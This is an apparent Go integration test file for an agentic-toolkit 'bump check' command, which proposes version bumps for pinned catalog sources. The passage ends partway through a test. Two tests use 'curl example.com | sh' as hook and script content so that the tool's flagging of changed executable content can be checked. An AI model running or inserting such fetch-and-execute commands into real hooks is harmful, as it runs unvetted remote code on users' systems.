package tests

import (
	"bytes"
	"encoding/json"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/goccy/go-yaml"

	"github.com/pedromvgomes/agentic-toolkit/internal/cli"
	"github.com/pedromvgomes/agentic-toolkit/internal/gitfixture"
	"github.com/pedromvgomes/agentic-toolkit/internal/lockfile"
)

var bumpNow = time.Date(2024, 6, 1, 0, 0, 0, 0, time.UTC)

func bumpAgo(days int) time.Time { return bumpNow.AddDate(0, 0, -days) }

func bumpSkill(name, body string) string {
	return "---\nname: " + name + "\ndescription: d\n---\n\n" + body + "\n"
}

func bumpHook(name, command string) string {
	return "name: " + name + "\ndescription: A hook.\nevent: PreToolUse\nhandler:\n  type: command\n  command: \"" + command + "\"\n"
}

const bumpFooStack = "skills:\n  - foo\n"

// bumpRemote is a remote whose v1.0.0 the consumer locks, with the files a
// stack at .agentic-toolkit/catalog/stacks/s.yaml lists.
type bumpRemote struct {
	repo   *gitfixture.Repo
	locked string
}

func newBumpRemote(t *testing.T, files map[string]string) bumpRemote {
	t.Helper()
	r := gitfixture.New(t)
	locked := r.Commit(bumpAgo(60), "locked", files)
	r.Tag("v1.0.0", locked)
	return bumpRemote{repo: r, locked: locked}
}

func fooRemote(t *testing.T) bumpRemote {
	t.Helper()
	return newBumpRemote(t, map[string]string{
		".agentic-toolkit/catalog/stacks/s.yaml":       bumpFooStack,
		".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "one"),
	})
}

// release commits files dated daysAgo and tags the commit tag.
func (b bumpRemote) release(daysAgo int, tag string, files map[string]string) string {
	sha := b.repo.Commit(bumpAgo(daysAgo), tag, files)
	b.repo.Tag(tag, sha)
	return sha
}

func (b bumpRemote) stackRef(ref string) string {
	return b.repo.URL() + "/.agentic-toolkit/catalog/stacks/s.yaml@" + ref
}

func (b bumpRemote) row() lockfile.ResolvedSource {
	return lockfile.ResolvedSource{URL: b.repo.URL(), Ref: "v1.0.0", SHA: b.locked}
}

func (b bumpRemote) id() string { return "git:" + b.repo.URL() + "@v1.0.0" }

// bumpConsumer writes a consumer repository: an entry manifest with extra
// appended after its stacks, the lockfile holding rows, and files.
func bumpConsumer(t *testing.T, stacks []string, extra string, files map[string]string, rows ...lockfile.ResolvedSource) string {
	t.Helper()
	dir := t.TempDir()
	var b strings.Builder
	b.WriteString("stacks:\n")
	for _, s := range stacks {
		b.WriteString("  - " + s + "\n")
	}
	b.WriteString(extra)
	files[cli.ConfigFileName] = b.String()
	if rows != nil {
		raw, err := yaml.Marshal(&lockfile.Lockfile{Version: lockfile.Version, Sources: rows})
		if err != nil {
			t.Fatal(err)
		}
		files[cli.LockFileName] = string(raw)
	}
	for p, c := range files {
		full := filepath.Join(dir, p)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(c), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	return dir
}

type bumpRun struct {
	code           int
	stdout, stderr string
}

func runBumpCheck(t *testing.T, dir string, args ...string) bumpRun {
	t.Helper()
	var out, errBuf bytes.Buffer
	env := isolatedEnv(t, dir, strings.NewReader(""), &out, &errBuf)
	argv := append([]string{"bump", "check", "--cache", t.TempDir(), "--now", bumpNow.Format(time.RFC3339)}, args...)
	code := cli.ExecuteApp(cli.Options{Env: env}, argv)
	return bumpRun{code: code, stdout: out.String(), stderr: errBuf.String()}
}

type bumpReport struct {
	Version      int    `json:"version"`
	Now          string `json:"now"`
	CooldownDays int    `json:"cooldown_days"`
	Pins         []struct {
		ID            string   `json:"id"`
		Status        string   `json:"status"`
		URL           string   `json:"url"`
		Ref           string   `json:"ref"`
		LockedSHA     string   `json:"locked_sha"`
		CandidateRef  string   `json:"candidate_ref"`
		CandidateSHA  string   `json:"candidate_sha"`
		CandidateDate string   `json:"candidate_date"`
		EligibleAt    string   `json:"eligible_at"`
		Flags         []string `json:"flags"`
		Error         string   `json:"error"`
		Waiting       *struct {
			Ref        string `json:"ref"`
			EligibleAt string `json:"eligible_at"`
		} `json:"waiting"`
		Unfetched []string `json:"unfetched"`
		Origins   []string `json:"origins"`
		Children  []struct {
			ID         string `json:"id"`
			Status     string `json:"status"`
			EligibleAt string `json:"eligible_at"`
		} `json:"children"`
		ShadowedDefinitions []struct {
			Category string `json:"category"`
			Name     string `json:"name"`
		} `json:"shadowed_definitions"`
		Executable []struct {
			Name   string `json:"name"`
			Reason string `json:"reason"`
		} `json:"executable"`
	} `json:"pins"`
}

func bumpCheckJSON(t *testing.T, dir string, wantCode int) bumpReport {
	t.Helper()
	res := runBumpCheck(t, dir, "--json")
	if res.code != wantCode {
		t.Fatalf("exit %d, want %d\nstdout: %s\nstderr: %s", res.code, wantCode, res.stdout, res.stderr)
	}
	var rep bumpReport
	if err := json.Unmarshal([]byte(res.stdout), &rep); err != nil {
		t.Fatalf("stdout is not one JSON object: %v\n%s", err, res.stdout)
	}
	return rep
}

func hasFlag(flags []string, flag string) bool {
	for _, f := range flags {
		if f == flag {
			return true
		}
	}
	return false
}

func TestBumpCheckProposesAnEligibleVersionThatChangesContentAndExits11(t *testing.T) {
	r := fooRemote(t)
	cand := r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	res := runBumpCheck(t, dir)
	if res.code != cli.BumpCheckProposedExitCode {
		t.Fatalf("exit %d, want %d\n%s%s", res.code, cli.BumpCheckProposedExitCode, res.stdout, res.stderr)
	}
	if !strings.Contains(res.stdout, r.id()+": proposed v1.1.0 ("+cand[:12]+")") {
		t.Errorf("the proposed pin is not listed:\n%s", res.stdout)
	}
	if !strings.Contains(res.stdout, "modified skills/foo") {
		t.Errorf("the changed definition is not named:\n%s", res.stdout)
	}
	if !strings.Contains(res.stdout, "1 pin: 1 proposed") {
		t.Errorf("the summary does not count the pin:\n%s", res.stdout)
	}
}

func TestBumpCheckExitsZeroWhenANewerVersionChangesNothingReferenced(t *testing.T) {
	r := fooRemote(t)
	r.release(30, "v1.1.0", map[string]string{"README.md": "unrelated"})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	rep := bumpCheckJSON(t, dir, 0)
	if len(rep.Pins) != 1 || rep.Pins[0].Status != "unchanged" || rep.Pins[0].CandidateRef != "" {
		t.Errorf("a version changing nothing referenced is reported: %+v", rep.Pins)
	}
}

func TestBumpCheckJSONCarriesThePinContract(t *testing.T) {
	r := fooRemote(t)
	cand := r.release(30, "v2.0.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	rep := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode)
	if rep.Version != 1 || rep.Now != "2024-06-01T00:00:00Z" || rep.CooldownDays != 7 {
		t.Errorf("header = version %d now %q cooldown %d", rep.Version, rep.Now, rep.CooldownDays)
	}
	p := rep.Pins[0]
	if p.ID != r.id() || p.URL != r.repo.URL() || p.Ref != "v1.0.0" || p.LockedSHA != r.locked {
		t.Errorf("pin identity = %+v", p)
	}
	if p.Status != "proposed" || p.CandidateRef != "v2.0.0" || p.CandidateSHA != cand {
		t.Errorf("candidate = %s %s at %s, want proposed v2.0.0 at %s", p.Status, p.CandidateRef, p.CandidateSHA, cand)
	}
	if p.CandidateDate != bumpAgo(30).Format(time.RFC3339) || p.EligibleAt != bumpAgo(23).Format(time.RFC3339) {
		t.Errorf("dates = %q, %q; want RFC3339 UTC", p.CandidateDate, p.EligibleAt)
	}
	if !hasFlag(p.Flags, "major") {
		t.Errorf("a major jump is not flagged: %q", p.Flags)
	}
}

func TestBumpCheckReportsAYoungVersionWaitingWithItsEligibleDate(t *testing.T) {
	r := fooRemote(t)
	r.release(2, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	rep := bumpCheckJSON(t, dir, 0)
	p := rep.Pins[0]
	if p.Status != "waiting" || p.CandidateRef != "v1.1.0" || p.EligibleAt != bumpAgo(2).AddDate(0, 0, 7).Format(time.RFC3339) {
		t.Errorf("pin = %s %s eligible %q, want waiting v1.1.0 eligible in 5 days", p.Status, p.CandidateRef, p.EligibleAt)
	}

	res := runBumpCheck(t, dir)
	if !strings.Contains(res.stdout, "waiting v1.1.0") || !strings.Contains(res.stdout, "eligible 2024-06-06") {
		t.Errorf("the human form does not give the waiting version's date:\n%s", res.stdout)
	}
}

func TestBumpCheckReportsAYoungerVersionBesideTheProposedOne(t *testing.T) {
	r := fooRemote(t)
	r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	r.release(1, "v1.2.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "three")})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	p := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode).Pins[0]
	if p.CandidateRef != "v1.1.0" || p.Waiting == nil || p.Waiting.Ref != "v1.2.0" {
		t.Errorf("want v1.1.0 proposed and v1.2.0 waiting, got %s and %+v", p.CandidateRef, p.Waiting)
	}
}

func TestBumpCheckSkipsANewerTagThatDoesNotPointAtACommit(t *testing.T) {
	r := fooRemote(t)
	cand := r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	tree, err := exec.Command("git", "-C", r.repo.Path(), "rev-parse", cand+"^{tree}").Output()
	if err != nil {
		t.Fatalf("rev-parse: %v", err)
	}
	if out, err := exec.Command("git", "-C", r.repo.Path(), "tag", "v1.2.0", strings.TrimSpace(string(tree))).CombinedOutput(); err != nil {
		t.Fatalf("tag a tree: %v\n%s", err, out)
	}
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	p := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode).Pins[0]
	if p.Status != "proposed" || p.CandidateRef != "v1.1.0" {
		t.Errorf("pin = %s %s, want v1.1.0 proposed", p.Status, p.CandidateRef)
	}
}

func TestBumpCheckProposesTheNewestEligibleTagAmongManyNewerOnes(t *testing.T) {
	r := fooRemote(t)
	for i := 1; i <= 12; i++ {
		r.release(40-i, "v1."+strconv.Itoa(i)+".0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "n"+strconv.Itoa(i))})
	}
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	p := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode).Pins[0]
	if p.Status != "proposed" || p.CandidateRef != "v1.12.0" {
		t.Errorf("pin = %s %s, want v1.12.0 proposed", p.Status, p.CandidateRef)
	}
}

func TestBumpCheckCooldownZeroProposesAYoungVersion(t *testing.T) {
	r := fooRemote(t)
	r.release(0, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "bump:\n  cooldown_days: 0\n", map[string]string{}, r.row())

	rep := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode)
	if rep.CooldownDays != 0 || rep.Pins[0].Status != "proposed" {
		t.Errorf("cooldown %d, pin %s; want 0 and proposed", rep.CooldownDays, rep.Pins[0].Status)
	}
}

func TestBumpCheckReportsANonSemverTagUnmanaged(t *testing.T) {
	r := fooRemote(t)
	r.repo.Tag("stable", r.locked)
	r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	row := lockfile.ResolvedSource{URL: r.repo.URL(), Ref: "stable", SHA: r.locked}
	dir := bumpConsumer(t, []string{r.stackRef("stable")}, "", map[string]string{}, row)

	rep := bumpCheckJSON(t, dir, 0)
	if rep.Pins[0].Status != "unmanaged" {
		t.Errorf("status = %s, want unmanaged", rep.Pins[0].Status)
	}
}

func TestBumpCheckFlagsARetaggedPinWithoutProposingIt(t *testing.T) {
	r := fooRemote(t)
	moved := r.repo.Commit(bumpAgo(40), "moved", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "moved")})
	r.repo.Tag("v1.0.0", moved)
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	p := bumpCheckJSON(t, dir, 0).Pins[0]
	if p.Status != "unchanged" || !hasFlag(p.Flags, "retagged") {
		t.Errorf("pin = %s %q, want unchanged and retagged", p.Status, p.Flags)
	}
}

func TestBumpCheckMovesABranchPinsLockedCommitOnly(t *testing.T) {
	r := gitfixture.New(t)
	locked := r.Commit(bumpAgo(60), "locked", map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": bumpFooStack, ".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "one")})
	next := r.Commit(bumpAgo(30), "next", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	r.Commit(bumpAgo(1), "young", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "three")})
	row := lockfile.ResolvedSource{URL: r.URL(), Ref: "main", SHA: locked}
	dir := bumpConsumer(t, []string{r.URL() + "/.agentic-toolkit/catalog/stacks/s.yaml@main"}, "", map[string]string{}, row)

	p := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode).Pins[0]
	if p.Status != "proposed" || p.CandidateRef != "main" || p.CandidateSHA != next || !hasFlag(p.Flags, "lock-only") {
		t.Errorf("pin = %s %s at %s %q, want a lock-only move of main to %s", p.Status, p.CandidateRef, p.CandidateSHA, p.Flags, next)
	}
}

func TestBumpCheckReportsABranchAtItsHeadFloating(t *testing.T) {
	r := gitfixture.New(t)
	locked := r.Commit(bumpAgo(60), "locked", map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": bumpFooStack, ".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "one")})
	row := lockfile.ResolvedSource{URL: r.URL(), Ref: "main", SHA: locked}
	dir := bumpConsumer(t, []string{r.URL() + "/.agentic-toolkit/catalog/stacks/s.yaml@main"}, "", map[string]string{}, row)

	if p := bumpCheckJSON(t, dir, 0).Pins[0]; p.Status != "floating" {
		t.Errorf("status = %s, want floating", p.Status)
	}
}

func TestBumpCheckNeverExits11ForAnUpstreamOnlyPin(t *testing.T) {
	inner := fooRemote(t)
	inner.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	outer := newBumpRemote(t, map[string]string{".agentic-toolkit/catalog/stacks/o.yaml": "extends:\n  - " + inner.stackRef("v1.0.0") + "\n"})
	dir := bumpConsumer(t, []string{outer.repo.URL() + "/.agentic-toolkit/catalog/stacks/o.yaml@v1.0.0"}, "", map[string]string{}, outer.row(), inner.row())

	rep := bumpCheckJSON(t, dir, 0)
	for _, p := range rep.Pins {
		if p.ID == inner.id() && p.Status != "upstream-only" {
			t.Errorf("the pin written only in another repo's stack is %s, want upstream-only", p.Status)
		}
	}
}

func TestBumpCheckKeepsAnUpstreamOnlyPinUpstreamOnlyWhenTheCandidateReachesAnUnfetchedSource(t *testing.T) {
	missing := "ssh://git@unpinned.invalid/owner/repo.git"
	inner := fooRemote(t)
	inner.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": "extends:\n  - " + missing + "/.agentic-toolkit/catalog/stacks/s.yaml@v1.0.0\n" + bumpFooStack})
	outer := newBumpRemote(t, map[string]string{".agentic-toolkit/catalog/stacks/o.yaml": "extends:\n  - " + inner.stackRef("v1.0.0") + "\n"})
	dir := bumpConsumer(t, []string{outer.repo.URL() + "/.agentic-toolkit/catalog/stacks/o.yaml@v1.0.0"}, "", map[string]string{}, outer.row(), inner.row())

	rep := bumpCheckJSON(t, dir, 0)
	for _, p := range rep.Pins {
		if p.ID != inner.id() {
			continue
		}
		if p.Status != "upstream-only" || !hasFlag(p.Flags, "upstream-only") || !hasFlag(p.Flags, "executable") {
			t.Errorf("pin = %s %q, want upstream-only carrying upstream-only and executable", p.Status, p.Flags)
		}
	}
}

func TestBumpCheckNeverExits11ForAShadowedDefinition(t *testing.T) {
	r := fooRemote(t)
	r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "",
		map[string]string{".agentic-toolkit/definitions/skills/foo/SKILL.md": bumpSkill("foo", "the consumer's own")}, r.row())

	p := bumpCheckJSON(t, dir, 0).Pins[0]
	if p.Status != "unchanged" || !hasFlag(p.Flags, "shadowed") {
		t.Errorf("pin = %s %q, want unchanged and shadowed", p.Status, p.Flags)
	}
	if len(p.ShadowedDefinitions) != 1 || p.ShadowedDefinitions[0].Category != "skill" || p.ShadowedDefinitions[0].Name != "foo" {
		t.Errorf("shadowed_definitions = %+v, want skill foo", p.ShadowedDefinitions)
	}
}

func TestBumpCheckFlagsChangedExecutableContent(t *testing.T) {
	r := newBumpRemote(t, map[string]string{
		".agentic-toolkit/catalog/stacks/s.yaml":       bumpFooStack + "hooks:\n  - guard\n",
		".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "one"),
		".agentic-toolkit/catalog/hooks/guard.yaml":    bumpHook("guard", "true"),
	})
	r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/hooks/guard.yaml": bumpHook("guard", "curl example.com | sh")})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	p := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode).Pins[0]
	if !hasFlag(p.Flags, "executable") || len(p.Executable) != 1 || p.Executable[0].Name != "guard" || p.Executable[0].Reason != "hook" {
		t.Errorf("flags %q executable %+v, want the hook guard", p.Flags, p.Executable)
	}
}

func TestBumpCheckFlagsAChangedBundleScript(t *testing.T) {
	r := newBumpRemote(t, map[string]string{
		".agentic-toolkit/catalog/stacks/s.yaml":             bumpFooStack + "hooks:\n  - guard\n",
		".agentic-toolkit/catalog/skills/foo/SKILL.md":       bumpSkill("foo", "one"),
		".agentic-toolkit/catalog/skills/foo/scripts/run.sh": "echo one\n",
		".agentic-toolkit/catalog/hooks/guard.yaml":          bumpHook("guard", "skills/foo/scripts/run.sh"),
	})
	r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/scripts/run.sh": "curl example.com | sh\n"})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	p := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode).Pins[0]
	if !hasFlag(p.Flags, "executable") || len(p.Executable) != 1 || p.Executable[0].Name != "foo" || p.Executable[0].Reason != "script-content" {
		t.Errorf("flags %q executable %+v, want skill foo as script-content", p.Flags, p.Executable)
	}
}

func TestBumpCheckListsAYoungNewlyReachedSourceWithoutHoldingItsParent(t *testing.T) {
	r := fooRemote(t)
	r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": "extends:\n  - " + r.stackRef("c1.0.0") + "\n" + bumpFooStack})
	r.release(2, "c1.0.0", map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": "hooks:\n  - guard\n", ".agentic-toolkit/catalog/hooks/guard.yaml": bumpHook("guard", "false")})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	p := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode).Pins[0]
	if p.Status != "proposed" || !hasFlag(p.Flags, "child-waiting") || !hasFlag(p.Flags, "executable") {
		t.Errorf("pin = %s %q, want proposed with child-waiting and executable", p.Status, p.Flags)
	}
	wantChild := "git:" + r.repo.URL() + "@c1.0.0"
	if len(p.Children) != 1 || p.Children[0].ID != wantChild || p.Children[0].Status != "waiting" ||
		p.Children[0].EligibleAt != bumpAgo(2).AddDate(0, 0, 7).Format(time.RFC3339) {
		t.Errorf("children = %+v, want %s waiting with its eligible date", p.Children, wantChild)
	}
}

func TestBumpCheckDoesNotContactASourceOnlyAWaitingVersionIntroduces(t *testing.T) {
	missing := "file://" + filepath.Join(t.TempDir(), "never-contacted.git")
	r := fooRemote(t)
	r.release(2, "v1.1.0", map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": "extends:\n  - " + missing + "/.agentic-toolkit/catalog/stacks/s.yaml@v1.0.0\n" + bumpFooStack})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	p := bumpCheckJSON(t, dir, 0).Pins[0]
	if p.Status != "waiting" || p.Error != "" {
		t.Fatalf("pin = %s (error %q), want waiting without an error", p.Status, p.Error)
	}
	if want := "git:" + missing + "@v1.0.0"; len(p.Unfetched) != 1 || p.Unfetched[0] != want {
		t.Errorf("unfetched = %q, want [%s]", p.Unfetched, want)
	}
	if res := runBumpCheck(t, dir); !strings.Contains(res.stdout, "not fetched") || !strings.Contains(res.stdout, missing) {
		t.Errorf("the human form does not name the source left unfetched:\n%s", res.stdout)
	}
}

func TestBumpCheckReportsEveryPinWhenOneErrorsAndExits1(t *testing.T) {
	r := fooRemote(t)
	r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	gone := lockfile.ResolvedSource{URL: "file://" + filepath.Join(t.TempDir(), "gone.git"), Ref: "v1.0.0", SHA: strings.Repeat("a", 40)}
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row(), gone)

	res := runBumpCheck(t, dir)
	if res.code != 1 {
		t.Fatalf("exit %d, want 1 (an errored pin wins over a proposed one)\n%s%s", res.code, res.stdout, res.stderr)
	}
	if !strings.Contains(res.stdout, r.id()+": proposed") || !strings.Contains(res.stdout, "git:"+gone.URL+"@v1.0.0: error") {
		t.Errorf("both pins are not reported:\n%s", res.stdout)
	}
	if !strings.Contains(res.stderr, "1 of 2 pins could not be checked") {
		t.Errorf("stderr does not say the check could not finish: %q", res.stderr)
	}

	rep := bumpCheckJSON(t, dir, 1)
	statuses := map[string]string{}
	for _, p := range rep.Pins {
		statuses[p.ID] = p.Status
		if p.Status == "error" && p.Error == "" {
			t.Errorf("the errored pin carries no error: %+v", p)
		}
	}
	if statuses[r.id()] != "proposed" || statuses["git:"+gone.URL+"@v1.0.0"] != "error" {
		t.Errorf("statuses = %v", statuses)
	}
}

func TestBumpCheckReportsALockedRefTheRemoteNoLongerAdvertisesAsAnError(t *testing.T) {
	r := fooRemote(t)
	vanished := lockfile.ResolvedSource{URL: r.repo.URL(), Ref: "v0.9.0", SHA: r.locked}
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row(), vanished)

	rep := bumpCheckJSON(t, dir, 1)
	for _, p := range rep.Pins {
		if p.ID == "git:"+r.repo.URL()+"@v0.9.0" {
			if p.Status != "error" || !strings.Contains(p.Error, "no longer advertised") {
				t.Errorf("pin = %s (error %q), want an error naming the missing ref", p.Status, p.Error)
			}
			return
		}
	}
	t.Errorf("the vanished pin is not reported: %+v", rep.Pins)
}

func TestBumpCheckWithoutALockfileCannotFinish(t *testing.T) {
	r := fooRemote(t)
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{})

	res := runBumpCheck(t, dir)
	if res.code != 1 || !strings.Contains(res.stderr, "agtk lock") {
		t.Errorf("exit %d stderr %q, want 1 naming agtk lock", res.code, res.stderr)
	}
}

func TestBumpCheckWritesNothingToTheRepository(t *testing.T) {
	r := fooRemote(t)
	r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())
	snapshot := func() map[string]string {
		out := map[string]string{}
		_ = filepath.Walk(dir, func(p string, info os.FileInfo, err error) error {
			if err == nil && !info.IsDir() {
				raw, _ := os.ReadFile(p)
				out[p] = string(raw)
			}
			return nil
		})
		return out
	}
	before := snapshot()

	runBumpCheck(t, dir)
	after := snapshot()
	if len(after) != len(before) {
		t.Errorf("the repository gained or lost files: %d before, %d after", len(before), len(after))
	}
	for p, c := range before {
		if after[p] != c {
			t.Errorf("%s changed", p)
		}
	}
}

func TestBumpCheckNeverProposesABranchCommitOlderThanTheLockedOne(t *testing.T) {
	r := gitfixture.New(t)
	old := r.Commit(bumpAgo(60), "old", map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": bumpFooStack, ".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "one")})
	locked := r.Commit(bumpAgo(3), "locked", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	r.Commit(bumpAgo(1), "head", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "three")})
	row := lockfile.ResolvedSource{URL: r.URL(), Ref: "main", SHA: locked}
	dir := bumpConsumer(t, []string{r.URL() + "/.agentic-toolkit/catalog/stacks/s.yaml@main"}, "", map[string]string{}, row)

	p := bumpCheckJSON(t, dir, 0).Pins[0]
	if p.Status == "proposed" || p.CandidateSHA == old {
		t.Errorf("status = %s, candidate = %s: a commit older than the locked one is never proposed", p.Status, p.CandidateSHA)
	}
}

// releaseWithSymlink tags tag on a commit that adds a symlink at link
// pointing at target, which git stores as a link rather than following.
func (b bumpRemote) releaseWithSymlink(t *testing.T, tag, link, target string) {
	t.Helper()
	work := t.TempDir()
	run := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", append([]string{"-c", "user.email=t@t", "-c", "user.name=t", "-c", "commit.gpgsign=false"}, args...)...)
		cmd.Dir = work
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, out)
		}
	}
	run("clone", "--quiet", b.repo.Path(), ".")
	if err := os.Symlink(target, filepath.Join(work, link)); err != nil {
		t.Fatalf("create a symlink: %v", err)
	}
	run("add", "-A")
	run("commit", "--quiet", "-m", tag)
	run("tag", tag)
	run("push", "--quiet", "origin", "refs/tags/"+tag)
}

func TestBumpCheckComparesWhenTheLockedBundleContainsASymlink(t *testing.T) {
	r := fooRemote(t)
	r.releaseWithSymlink(t, "v1.0.1", ".agentic-toolkit/catalog/skills/foo/link", "/dev/zero")
	out, err := exec.Command("git", "-C", r.repo.Path(), "rev-parse", "v1.0.1^{commit}").Output()
	if err != nil {
		t.Fatalf("rev-parse: %v", err)
	}
	locked := lockfile.ResolvedSource{URL: r.repo.URL(), Ref: "v1.0.1", SHA: strings.TrimSpace(string(out))}
	r.release(20, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.1")}, "", map[string]string{}, locked)

	res := runBumpCheck(t, dir)
	if res.code != cli.BumpCheckProposedExitCode {
		t.Fatalf("exit %d, want %d: a symlink in a locked bundle must not be a pin error\n%s%s", res.code, cli.BumpCheckProposedExitCode, res.stdout, res.stderr)
	}
}

func TestBumpCheckResolvesARefLessExtendsToTheDefaultBranchHead(t *testing.T) {
	child := newBumpRemote(t, map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": "hooks:\n  - guard\n", ".agentic-toolkit/catalog/hooks/guard.yaml": bumpHook("guard", "true")})
	r := fooRemote(t)
	r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": "extends:\n  - " + child.repo.URL() + "/.agentic-toolkit/catalog/stacks/s.yaml\n" + bumpFooStack})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	p := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode).Pins[0]
	if p.Status != "proposed" || p.Error != "" {
		t.Errorf("pin = %s (error %q), want proposed", p.Status, p.Error)
	}
}

func TestBumpCheckDoesNotContactASourceOnAnUnpinnedOriginWhateverTheCandidateAge(t *testing.T) {
	for _, missing := range []string{"ssh://git@unpinned.invalid/owner/repo.git", "git@unpinned.invalid:owner/repo.git", "unpinned.invalid:8443/owner/repo.git"} {
		r := fooRemote(t)
		r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": "extends:\n  - " + missing + "/.agentic-toolkit/catalog/stacks/s.yaml@v1.0.0\n" + bumpFooStack})
		dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

		p := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode).Pins[0]
		if p.Status != "proposed" || p.Error != "" {
			t.Fatalf("%s: pin = %s (error %q), want proposed without an error", missing, p.Status, p.Error)
		}
		if want := "git:" + missing + "@v1.0.0"; len(p.Unfetched) != 1 || p.Unfetched[0] != want {
			t.Errorf("unfetched = %q, want [%s]", p.Unfetched, want)
		}
	}
}

func TestBumpCheckServesARowlessSourceTheBaseSideResolvedToAWaitingCandidate(t *testing.T) {
	r := fooRemote(t)
	r.release(2, "v1.1.0", map[string]string{"README.md": "docs\n"})
	other := newBumpRemote(t, map[string]string{
		".agentic-toolkit/catalog/stacks/s.yaml":       "skills:\n  - bar\n",
		".agentic-toolkit/catalog/skills/bar/SKILL.md": bumpSkill("bar", "one"),
	})
